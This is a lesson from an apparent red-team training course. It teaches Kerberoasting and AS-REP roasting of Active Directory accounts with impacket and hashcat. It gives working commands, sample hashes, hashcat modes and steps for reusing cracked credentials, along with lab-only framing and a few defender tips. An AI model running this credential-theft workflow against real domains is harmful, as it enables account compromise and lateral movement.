---
title: Kerberoasting and AS-REP Roasting
status: draft
level: intermediate
time: 90 min
created: 2026-12-20
prerequisites: [07-active-directory/01-ad-fundamentals, 04-password-attacks/02-hash-cracking]
tools: [impacket-GetUserSPNs, impacket-GetNPUsers, netexec, hashcat]
lab-safe: yes
---

# Lesson 07.03 — Kerberoasting and AS-REP Roasting

> After this lesson you can request crackable Kerberos hashes for service accounts (Kerberoast) and pre-auth-disabled accounts (AS-REP roast), then crack them offline.

## 1. Concept

Both attacks ask the KDC for something encrypted with a *user account's* password hash, then crack it offline — no lockout risk.

- **Kerberoasting:** any domain user can request a **TGS** for any **SPN**. The TGS is encrypted with the service account's password hash. Request it, crack it. Service accounts often have weak, never-expiring passwords.
- **AS-REP roasting:** accounts with **"Do not require Kerberos pre-authentication"** will return an **AS-REP** to anyone — no password needed to request it. That AS-REP is encrypted with the account's hash. Request it, crack it.

Analogy: the KDC hands out sealed envelopes locked with the account's password. You collect the envelope legitimately and brute-force the lock at home.

New terms (→ `GLOSSARY.md`): **Kerberoast**, **AS-REP roast**, **pre-authentication**, **SPN**, **RC4 (etype 23) hash**.

## 2. Why it matters

- **Defender's view:** fix with long (25+ char) managed service-account passwords (gMSA), require pre-auth, and monitor 4769 with RC4. These are the two most common real-world AD escalations.
- **Attacker's view:** often the *first* privilege gain from a low-priv user — one weak service password becomes a stronger account.

## 3. Essential commands

| Command | What it does |
|---------|--------------|
| `impacket-GetUserSPNs corp.local/u:pass -dc-ip DC -request` | Kerberoast: dump TGS hashes |
| `nxc ldap DC -u u -p p --kerberoasting out.txt` | Kerberoast via NetExec |
| `impacket-GetNPUsers corp.local/ -usersfile users.txt -dc-ip DC` | AS-REP roast (no creds needed) |
| `impacket-GetNPUsers corp.local/u:pass -request -dc-ip DC` | AS-REP roast (authenticated) |
| `hashcat -m 13100 tgs.txt rockyou.txt` | Crack Kerberoast TGS |
| `hashcat -m 18200 asrep.txt rockyou.txt` | Crack AS-REP |

## 4. Demonstration

**Kerberoast** (need any valid domain creds):

```bash
impacket-GetUserSPNs corp.local/jdoe:'Spring2026!' -dc-ip 192.168.56.10 -request -outputfile tgs.txt
```

```text
ServicePrincipalName    Name         MemberOf
MSSQL/sql01.corp.local  svc_sql      ...
$krb5tgs$23$*svc_sql$CORP.LOCAL$...  ← the crackable hash
```

```bash
hashcat -m 13100 tgs.txt /usr/share/wordlists/rockyou.txt
# → svc_sql:Password123!
```

**AS-REP roast** — first find accounts without pre-auth (BloodHound query "AS-REP Roastable users"), then:

```bash
impacket-GetNPUsers corp.local/ -usersfile users.txt -dc-ip 192.168.56.10 -no-pass -format hashcat
```

```text
$krb5asrep$23$asmith@CORP.LOCAL:...
```

```bash
hashcat -m 18200 asrep.txt /usr/share/wordlists/rockyou.txt
# → asmith:Summer2025
```

What to notice: Kerberoast needs *a* credential; AS-REP roasting can need *none* (just a username list) if an account has pre-auth disabled. Both produce offline-crackable hashes — zero lockout risk. Feed cracked creds back into BloodHound (mark Owned) to extend your path.

## 5. Hands-on practice

Target: *your own AD lab (configure one SPN account and one no-pre-auth account).*

1. With a low-priv cred, Kerberoast with `GetUserSPNs -request`.
2. Crack the TGS with `hashcat -m 13100`.
3. Build a user list; AS-REP roast with `GetNPUsers`.
4. Crack the AS-REP with `hashcat -m 18200`.
5. Validate the cracked creds with `nxc smb` and re-collect BloodHound.

## 6. Verification

- [ ] I obtained and cracked a Kerberoast TGS.
- [ ] I obtained and cracked an AS-REP hash.
- [ ] I used the correct hashcat modes (13100 / 18200).
- [ ] I validated and reused the cracked credentials.

## 7. Check yourself

1. Why can any domain user Kerberoast any SPN?
2. What condition makes an account AS-REP roastable?
3. Why are these attacks "lockout-safe"?
4. Which hashcat mode cracks each?

(Answers at the bottom.)

## 8. Ethics and safety note

These request real tickets from a live KDC and crack real service passwords. Lab/authorized domains only. Redact cracked service-account passwords in any writeup. See `01-docs/ETHICS-AND-LEGAL.md`.

## 9. Documentation

Save the roasting commands, hashes (lab), modes, and (redacted) cracked creds to `12-labs/<ad-lab>/`. Commit:

```bash
git add -A && git commit -m "redteam: add ad 07.03 (kerberoast and asrep)"
```

## Troubleshooting

| Problem | Likely cause | Fix |
|---------|--------------|-----|
| `GetUserSPNs` KRB_AP_ERR_SKEW | Clock skew | `ntpdate DC` before requesting |
| No SPNs returned | No roastable accounts | Check BloodHound "Kerberoastable"; need valid creds |
| AS-REP returns nothing | Pre-auth required on all | Find a no-pre-auth account; verify usernames |
| hashcat won't crack | Weak wordlist | Add rules; service pw may be strong — try another path |

## Further reading

- Impacket GetUserSPNs/GetNPUsers docs; HackTricks Kerberoasting & AS-REP; BloodHound roastable queries.

## Answers

1. Requesting a TGS for any SPN is normal Kerberos behavior available to all authenticated users; the TGS leaks the service account's hash.
2. The account has "Do not require Kerberos pre-authentication" set, so the KDC returns an AS-REP without verifying a password.
3. You crack the obtained hash *offline*; no failed logins hit the account, so lockout policy never triggers.
4. Kerberoast = `-m 13100`; AS-REP = `-m 18200`.
